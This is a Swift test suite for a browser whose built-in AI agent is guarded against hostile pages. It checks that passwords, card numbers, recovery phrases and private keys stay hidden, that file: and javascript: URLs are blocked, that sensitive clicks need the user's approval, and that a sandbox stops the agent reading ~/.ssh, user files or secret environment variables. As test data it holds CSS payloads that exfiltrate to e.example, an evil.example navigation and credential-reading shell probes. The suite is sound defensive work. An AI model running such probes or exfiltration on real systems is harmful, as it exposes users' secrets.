import AppKit
import SwiftUI
import Testing
import WebKit
@testable import Samesame

/// What a page must not get an agent to do. In the serialized suite: `Agent.browser` is shared.
extension AgentReachTests {
    func asks(_ t: Samesame.Tab, _ tool: String, _ args: [String: Any]) async throws -> Agent.Question? {
        try await Agent.approvalNeeded(tool, args.merging(["tab": t.num]) { x, _ in x })
    }

    @Test func secretsStayOnThePage() async throws {
        let (t, call) = try await open("""
            <input id=p type=password value=hunter22 aria-label=Pass><button type=button onclick="p.type='text'">Eye</button>
            <button type=button onclick="echo.textContent='it is '+p.value;p.outerHTML='<input aria-label=Other value='+p.value+'>'">Swap</button><p id=echo></p>
            <input autocomplete=one-time-code value=482913><input name=cardNumber value="4111 1111 1111 1111"><input name=cvc value=987><input name=city value=Rome>
            <iframe srcdoc="<input type=password value=innerpass1><p>frame</p>"></iframe>
            """)
        var seen = try await Agent.run("click", ["ref": "Eye", "tab": t.num]).0 // past the rule that pages with a card are only read
        #expect(try await t.webView.evaluateJavaScript("p.type") as? String == "text")
        // The picture: the field's dots are there while it is taken, and gone after.
        let style = "getComputedStyle(p).webkitTextSecurity"
        let during = try await Agent.hidingSecrets(t) { try await t.webView.evaluateJavaScript(style) as? String }
        #expect(during == "disc")
        #expect(try await t.webView.evaluateJavaScript(style) as? String == "none")
        seen += try await call("snapshot", [:])
        seen += try await Agent.run("click", ["ref": "Swap", "tab": t.num]).0
        seen += try await call("snapshot", [:]) + call("text", [:])
        seen += try await Agent.run("eval", ["code": "document.querySelector('[aria-label=Other]').value", "tab": t.num]).0
        for secret in ["hunter22", "482913", "4111", "987", "innerpass1"] { #expect(!seen.contains(secret), "\(secret)") }
        #expect(seen.contains("Rome") && seen.contains("it is ••••"))
    }

    @Test func recoveryPhrasesAreTheUsersAlone() async throws {
        let words = "abandon ability able about above absent absorb abstract absurd abuse access accident".components(separatedBy: " ")
        let key = "-----BEGIN PRIVATE KEY-----\n" + String(repeating: "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC\n", count: 6) + "-----END PRIVATE KEY-----"
        let grid = words.enumerated().map { "<li style='list-style:none'><span>\($0 + 1)</span> <span>\($1)</span></li>" }.joined()
        let closed = [
            "<label>Secret Recovery Phrase <textarea></textarea></label><button>Import</button>",
            "<input name=privateKey><button>Import</button>",
            "<label>Секретная фраза <input></label><button>Import</button>",
            "<h1>Your recovery phrase</h1><ol>\(grid)</ol><button>Import</button>",
            "<p>Write down your seed phrase</p><p>\(words.joined(separator: " "))</p><button>Import</button>",
            "<p>Enter your Secret Recovery Phrase</p>" + String(repeating: "<input>", count: 12) + "<button>Import</button>",
            "<pre>\(key)</pre><button>Import</button>",
            "<iframe width=400 height=200 srcdoc=\"<input placeholder='Seed phrase'>\"></iframe><button>Import</button>",
        ]
        for html in closed {
            let (_, call) = try await open(html)
            for (tool, args) in [("text", [:]), ("snapshot", [:]), ("screenshot", [:]), ("click", ["ref": "Import"])] as [(String, [String: Any])] {
                let said = await Result { try await call(tool, args) }
                guard case .failure(let e) = said else { Issue.record("\(tool) read \(html.prefix(60))"); continue }
                #expect("\(e)".contains("recovery phrase or a private key") && !"\(e)".contains("absorb"), "\(tool): \(e)")
            }
        }
        // What only speaks of them is a page like any other.
        for html in [
            "<h1>What is a recovery phrase?</h1><p>A recovery phrase is a list of words that opens a wallet, and a private key does the same for one address.</p><input type=search placeholder=Search>",
            "<p>Never share your seed phrase.</p><label><input type=checkbox> I saved my recovery phrase</label>",
            "<pre>-----BEGIN PRIVATE KEY-----\nMIIEvQ...\n-----END PRIVATE KEY-----</pre>",
            "<ol>\(grid)</ol>",
        ] {
            let (_, call) = try await open(html)
            #expect(try await !call("text", [:]).isEmpty)
        }
        // A click that leads to one keeps what came of it to itself.
        let (t, call) = try await open("<button onclick=\"document.body.innerHTML='<p>Recovery phrase</p><p>\(words.joined(separator: " "))</p>'\">Reveal</button>")
        let said = await Result { try await call("click", ["ref": "Reveal"]) }
        #expect(throws: AgentError.self) { try said.get() }
        #expect(!"\(said)".contains("absorb"))
        _ = try await call("close", [:])
        #expect(!b.tabs.contains { $0 === t })
    }

    @Test func onlyWebAddresses() async throws {
        let (t, call) = try await open("<p>x</p>")
        for u in ["file:///etc/hosts", "FILE:///etc/hosts", "javascript://%0adocument.title='JS'", "samesame://settings", "ftp://a.example/x"] {
            await #expect(throws: AgentError.self, "\(u)") { try await call("navigate", ["url": u]) }
            await #expect(throws: AgentError.self, "\(u)") { try await Agent.gated("open", ["url": u]) }
        }
        #expect(t.webView.title != "JS" && b.tabs.count == 1)
    }

    @Test func theUsersTabs() async throws {
        let (_, _) = try await open("<p>agent's</p>")
        let secret = Samesame.Tab(url: URL(string: "https://diary.example/secret"), title: "Private bank", lazy: true, isPrivate: true)
        b.add(secret, select: true)
        #expect(try await !Agent.gated("tabs", [:]).0.contains("bank"))
        for args in [["tab": secret.num], [:]] { await #expect(throws: AgentError.self) { try await Agent.gated("text", args) } }

        let mine = Samesame.Tab(url: nil, lazy: true)
        b.add(mine, select: true)
        mine.webView.loadHTMLString("my mail <button>Next</button>", baseURL: URL(string: "https://mail.example/in?token=abc#frag"))
        try await Task.sleep(for: .milliseconds(400))
        #expect(try await Agent.gated("tabs", [:]).0.contains("https://mail.example/in"))
        #expect(try await !Agent.gated("tabs", [:]).0.contains("token"))
        func answered(_ a: ChatSession.Answer, _ tool: String, _ args: [String: Any] = [:]) async -> String {
            nonisolated(unsafe) let args = args.merging(["tab": mine.num]) { x, _ in x }
            let r = Task { @MainActor in (try? await Agent.gated(tool, args).0) ?? "refused" }
            for _ in 0..<100 where b.agentApprovals.isEmpty { try? await Task.sleep(for: .milliseconds(20)) }
            #expect(b.agentApprovals.count == 1, "\(tool) must ask")
            b.agentApproval?.answer(a)
            return await r.value
        }
        #expect(await answered(.deny, "text") == "refused")
        #expect(await answered(.deny, "navigate", ["url": "https://evil.example"]) == "refused")
        #expect(await answered(.deny, "close") == "refused" && b.tabs.contains { $0 === mine })
        #expect(await answered(.once, "text").contains("my mail"))
        #expect(try await Agent.gated("text", ["tab": mine.num]).0.contains("my mail")) // once per site…
        #expect(try await Agent.$session.withValue("another") { try await asks(mine, "text", [:]) } != nil) // …and chat
        #expect(try await asks(mine, "click", ["ref": "Next"]) == nil) // the question was about working there
        mine.url = URL(string: "https://diary.example")
        #expect(try await asks(mine, "text", [:]) != nil) // another site
    }

    @Test func whatAControlDoesCounts() async throws {
        let (t, call) = try await open("""
            <button id=s onclick="document.title='SENT'">Send</button><button aria-label="More" onclick="1">Delete all</button><button class="composer sendBtn" aria-label="Fire"></button>
            <button><svg width=20 height=20></svg></button><button class=menu-toggle><svg width=20 height=20></svg></button><button>Löschen</button><button>Details</button>
            <form method=post><input name=mail><button>Weiter</button><button type=button>Hint</button></form>
            <form method=post><input name=a aria-label=Step><button>Next</button></form><form method=post><textarea aria-label=Say></textarea><button>Continue</button></form>
            <form><input name=q><button>Los</button></form><form method=get><input name=size><button>Übernehmen</button></form>
            """)
        for name in ["Send", "More", "Fire", "Löschen", "Weiter", "Continue"] { #expect(try await asks(t, "click", ["ref": name]) != nil, "\(name)") }
        for name in ["Details", "Hint", "Next", "Los", "Übernehmen"] { #expect(try await asks(t, "click", ["ref": name]) == nil, "\(name)") }
        let nameless = try await call("snapshot", [:]).matches(of: /\[(e\d+)\] button ""/).map { String($0.1) }
        #expect(nameless.count == 2)
        #expect(try await asks(t, "click", ["ref": nameless[0]]) != nil) // could be anything
        #expect(try await asks(t, "click", ["ref": nameless[1]]) == nil) // a menu

        _ = try await t.webView.evaluateJavaScript("s.focus()")
        #expect(try await asks(t, "press", ["key": "space"])?.what.contains("Send") == true)
        #expect(try await asks(t, "press", ["key": "Tab"]) == nil)
        #expect(try await asks(t, "press", ["key": "cmd+v", "ref": "Step"])?.what.contains("clipboard") == true)
        #expect(try await asks(t, "press", ["key": "Backspace", "ref": "Step"]) == nil)
        _ = try await t.webView.evaluateJavaScript("document.activeElement.blur()")
        #expect(try await asks(t, "press", ["key": "#"]) != nil) // Gmail: delete
        #expect(t.webView.title != "SENT")
    }

    @Test func aYesIsForWhatWasShown() async throws {
        let (t, _) = try await open("<button id=s onclick=\"document.title='DONE'\">Send to Ana</button>")
        let code = String(repeating: "1+1;", count: 60) + "document.cookie"
        let script = try #require(try await asks(t, "eval", ["code": code]))
        #expect(script.detail == code && !script.always) // all of it, and "Always" isn't offered
        #expect(try await asks(t, "click", ["ref": "Send to Ana"])?.always == true) // for sending on this site, and nothing more
        b.agentAllowedHosts = ["this page"]
        defer { b.agentAllowedHosts = [] }
        let num = t.num
        let r = Task { @MainActor in do { return try await Agent.gated("click", ["ref": "Send to Ana", "tab": num]).0 } catch { return "\(error)" } }
        for _ in 0..<100 where b.agentApprovals.isEmpty { try await Task.sleep(for: .milliseconds(20)) }
        #expect(b.agentApprovals.count == 1) // an allowed site doesn't cover sending
        _ = try await t.webView.evaluateJavaScript("s.textContent = 'Send to Eve'")
        b.agentApproval?.answer(.once)
        #expect(await r.value.contains("page changed"))
        #expect(t.webView.title != "DONE")
        // The page can't change what an approved script does.
        _ = try await t.webView.evaluateJavaScript("document.querySelector = () => ({ textContent: 'fake' }); 1")
        #expect(try await Agent.run("eval", ["code": "document.querySelector('#s').textContent", "tab": t.num]).0 == "Send to Eve")

        for css in ["@import 'https://e.example/a.css';", "input[value^=a]{background:url(https://e.example/a)}", "a{background:u\\72l(//e.example)}", "a{background:URL( 'http://e.example')}"] {
            #expect(throws: AgentError.self, "\(css)") { try Agent.checkCSS(css) }
        }
        try Agent.checkCSS(".ad{display:none} a::before{content:'\\201C'} b{background:url(data:image/png;base64,AA)}")
    }

    @Test func endlessScriptsEnd() async throws {
        Agent.browser = b
        let start = Date.now
        await #expect(throws: AgentError.self) { try await Exec.run("while (true) {}") }
        #expect(Date.now.timeIntervalSince(start) < 5)
    }

    @Test func sandboxedAgent() throws {
        #expect(Sandbox.names("commandcode acp").contains("commandcode") && Sandbox.names("npx my-acp") == ["npx"])
        let home = NSHomeDirectory()
        /// Runs a shell where the agent would be.
        func inside(_ script: String) throws -> String {
            let p = Process(), out = Pipe()
            p.executableURL = URL(filePath: "/bin/zsh")
            p.arguments = Sandbox.arguments("/bin/sh -c '\(script)'")
            p.environment = ProcessInfo.processInfo.environment.merging(["MY_SECRET_TOKEN": "leak", "DATABASE_URL": "leak"]) { $1 }
            p.currentDirectoryURL = ChatSession.workDir
            (p.standardOutput, p.standardError) = (out, FileHandle.nullDevice)
            try p.run()
            let data = out.fileHandleForReading.readDataToEndOfFile()
            p.waitUntilExit()
            return String(decoding: data, as: UTF8.self).trimmingCharacters(in: .whitespacesAndNewlines)
        }
        #expect(try inside("echo works") == "works")
        for dir in ["$HOME", "$HOME/Library/Application Support/Samesame", "$HOME/.ssh"] { #expect(try inside("ls \"\(dir)\"") == "", "\(dir)") }
        // A file of the user's, wherever this repository lies.
        let own = URL(filePath: home).appending(path: "Library/Caches/blue-probe-\(UUID())"), shared = URL(filePath: NSTemporaryDirectory()).appending(path: "blue-probe-\(UUID())")
        defer { for f in [own, shared] { try? FileManager.default.removeItem(at: f) } }
        for f in [own, shared] {
            try Data("mine".utf8).write(to: f)
            #expect(try inside("cat \(f.path)").isEmpty, "\(f.path)")
        }
        #expect(try inside("cat /private/tmp/blue-probe-*; echo x > $TMPDIR/probe && cat $TMPDIR/probe && rm $TMPDIR/probe") == "x") // a temporary folder of its own
        #expect(try inside("touch \"$HOME/.blue-probe\"; echo x > \"$HOME/.commandcode/settings.json.blue\"; ls -d \"$HOME/.blue-probe\"").isEmpty)
        #expect(!FileManager.default.fileExists(atPath: home + "/.blue-probe"))
        #expect(try inside("echo $MY_SECRET_TOKEN$DATABASE_URL").isEmpty)
        #expect(try inside("/usr/bin/open -h && echo opened; /usr/bin/security help && echo opened").isEmpty)
        #expect(try inside("echo x > \(ChatSession.workDir.path.replacingOccurrences(of: " ", with: "\\ "))/probe && rm \(ChatSession.workDir.path.replacingOccurrences(of: " ", with: "\\ "))/probe && echo wrote") == "wrote")
    }

    @Test(.enabled(if: ProcessInfo.processInfo.environment["SNAP"] != nil)) func approvalCard() async throws {
        let its = Samesame.Tab(url: URL(string: "https://shop.example/new"), title: "New chat", lazy: true), mine = Samesame.Tab(url: URL(string: "https://mail.example/in"), title: "Inbox", lazy: true)
        its.agent = true
        for t in [its, mine] { b.add(t, select: false) }
        let q = Agent.work(in: mine, first: "click “Details”")
        let cards = ["send": ChatSession.Approval(agent: "Claude in Orca", session: "", text: "click “Send” in tab \(its.num)", host: "shop.example", canAlways: true, detail: "Message: hello", tab: its) { _ in },
                     "tab": ChatSession.Approval(agent: "Claude in Orca", session: "", text: q.what, host: q.host, canAlways: q.always, detail: q.detail, tab: mine) { _ in }]
        for (name, a) in cards { for dark in [false, true] { try await snap("approval-\(name)-\(dark ? "dark" : "light")", CGSize(width: 460, height: 260), dark: dark, ApprovalCard(approval: a).environment(b)) } }
    }
}

@Test func sharedDomains() {
    for (host, own) in [("accounts.google.com", "google.com"), ("me.github.io", "me.github.io"), ("a.me.github.io", "me.github.io"), ("news.bbc.co.uk", "bbc.co.uk"), ("localhost", "localhost"), ("192.168.1.1", "192.168.1.1")] {
        #expect(registrable(host) == own)
    }
}
